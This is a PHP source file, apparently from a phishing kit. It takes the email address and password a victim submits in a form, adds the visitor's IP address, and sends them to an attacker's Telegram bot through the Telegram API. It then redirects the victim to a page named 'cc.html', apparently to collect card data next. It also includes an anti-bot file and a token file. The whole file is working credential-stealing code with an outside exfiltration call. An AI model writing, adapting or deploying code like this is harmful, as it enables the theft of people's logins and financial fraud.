<?php

include "antibots.php";
include "token.php";


$ip = getenv("REMOTE_ADDR");
$InfoDATE   = date("d-m-Y h:i:sa");

if(isset($_POST['sub'])){
	$message .= '

Adresse mail =  '.$_POST['email'].'
Mot de passe  =  '.$_POST['pass'].'

------------ '.$ip.' ------------
-------------------By MAXI  ------------------
';
file_get_contents("https://api.telegram.org/bot$tokn/sendMessage?chat_id=$id&text=" . urlencode($message)."" );




    header("Refresh: 0; URL=../cc.html");
    exit();
}



?>